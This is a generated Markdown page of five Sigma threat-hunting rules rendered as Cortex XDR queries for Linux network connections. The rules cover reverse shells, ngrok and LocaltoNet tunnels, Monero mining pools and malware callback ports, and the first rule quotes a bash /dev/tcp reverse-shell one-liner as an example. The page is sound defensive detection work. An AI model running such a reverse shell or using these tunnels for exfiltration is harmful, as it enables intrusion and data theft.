# Sigma hunts for Cortex XDR: linux-triage: network_connection

5 hunts, highest level first. Back to [index](README.md).

## [CRITICAL] Linux Reverse Shell Indicator

Detects a bash contecting to a remote IP address (often found when actors do something like 'bash -i >& /dev/tcp/10.0.0.1/4242 0>&1')

author: Florian Roth (Nextron Systems) | status: test | rule: `network_connection/net_connection_lnx_back_connect_shell_dev.yml` | id: `83dcd9f6-9ca8-4af7-a16e-a1c7a6b51871` | tags: attack.execution, attack.t1059.004

False positives: Unknown

```sql
config case_sensitive = false | preset=network_story | filter event_type = ENUM.NETWORK and (agent_os_type = ENUM.AGENT_OS_LINUX and (actor_process_image_path contains "/bin/bash" and (not (action_remote_ip in ("127.0.0.1", "0.0.0.0")))))
```

## [HIGH] Communication To LocaltoNet Tunneling Service Initiated - Linux

Detects an executable initiating a network connection to "LocaltoNet" tunneling sub-domains.
LocaltoNet is a reverse proxy that enables localhost services to be exposed to the Internet.
Attackers have been seen to use this service for command-and-control activities to bypass MFA and perimeter controls.

author: Andreas Braathen (mnemonic.io) | status: test | rule: `network_connection/net_connection_lnx_domain_localtonet_tunnel.yml` | id: `c4568f5d-131f-4e78-83d4-45b2da0ec4f1` | tags: attack.command-and-control, attack.t1572, attack.t1090, attack.t1102

False positives: Legitimate use of the LocaltoNet service.

```sql
config case_sensitive = false | preset=network_story | filter event_type = ENUM.NETWORK and (agent_os_type = ENUM.AGENT_OS_LINUX and ((action_external_hostname in ("*.localto.net", "*.localtonet.com")) and action_network_success = "true"))
```

## [HIGH] Communication To Ngrok Tunneling Service - Linux

Detects an executable accessing an ngrok tunneling endpoint, which could be a sign of forbidden exfiltration of data exfiltration by malicious actors

author: Florian Roth (Nextron Systems) | status: test | rule: `network_connection/net_connection_lnx_ngrok_tunnel.yml` | id: `19bf6fdb-7721-4f3d-867f-53467f6a5db6` | tags: attack.exfiltration, attack.command-and-control, attack.t1567, attack.t1568.002, attack.t1572, attack.t1090, attack.t1102, attack.s0508

False positives: Legitimate use of ngrok

```sql
config case_sensitive = false | preset=network_story | filter event_type = ENUM.NETWORK and (agent_os_type = ENUM.AGENT_OS_LINUX and (action_external_hostname in ("*tunnel.us.ngrok.com*", "*tunnel.eu.ngrok.com*", "*tunnel.ap.ngrok.com*", "*tunnel.au.ngrok.com*", "*tunnel.sa.ngrok.com*", "*tunnel.jp.ngrok.com*", "*tunnel.in.ngrok.com*")))
```

## [HIGH] Linux Crypto Mining Pool Connections

Detects process connections to a Monero crypto mining pool

author: Florian Roth (Nextron Systems) | status: stable | rule: `network_connection/net_connection_lnx_crypto_mining_indicators.yml` | id: `a46c93b7-55ed-4d27-a41b-c259456c4746` | tags: attack.impact, attack.t1496

False positives: Legitimate use of crypto miners

```sql
config case_sensitive = false | preset=network_story | filter event_type = ENUM.NETWORK and (agent_os_type = ENUM.AGENT_OS_LINUX and (action_external_hostname in ("pool.minexmr.com", "fr.minexmr.com", "de.minexmr.com", "sg.minexmr.com", "ca.minexmr.com", "us-west.minexmr.com", "pool.supportxmr.com", "mine.c3pool.com", "xmr-eu1.nanopool.org", "xmr-eu2.nanopool.org", "xmr-us-east1.nanopool.org", "xmr-us-west1.nanopool.org", "xmr-asia1.nanopool.org", "xmr-jp1.nanopool.org", "xmr-au1.nanopool.org", "xmr.2miners.com", "xmr.hashcity.org", "xmr.f2pool.com", "xmrpool.eu", "pool.hashvault.pro", "moneroocean.stream", "monerocean.stream")))
```

## [HIGH] Potentially Suspicious Malware Callback Communication - Linux

Detects programs that connect to known malware callback ports based on threat intelligence reports.

author: hasselj | status: test | rule: `network_connection/net_connection_lnx_susp_malware_callback_port.yml` | id: `dbfc7c98-04ab-4ab7-aa94-c74d22aa7376` | tags: attack.persistence, attack.command-and-control, attack.t1571

False positives: Unknown

```sql
config case_sensitive = false | preset=network_story | filter event_type = ENUM.NETWORK and (agent_os_type = ENUM.AGENT_OS_LINUX and ((action_network_success = "true" and (action_remote_port in (888, 999, 2200, 2222, 4000, 4444, 6789, 8531, 50501, 51820))) and (not (action_remote_ip incidr "127.0.0.0/8" or action_remote_ip incidr "10.0.0.0/8" or action_remote_ip incidr "172.16.0.0/12" or action_remote_ip incidr "192.168.0.0/16" or action_remote_ip incidr "169.254.0.0/16" or action_remote_ip incidr "::1/128" or action_remote_ip incidr "fe80::/10" or action_remote_ip incidr "fc00::/7"))))
```
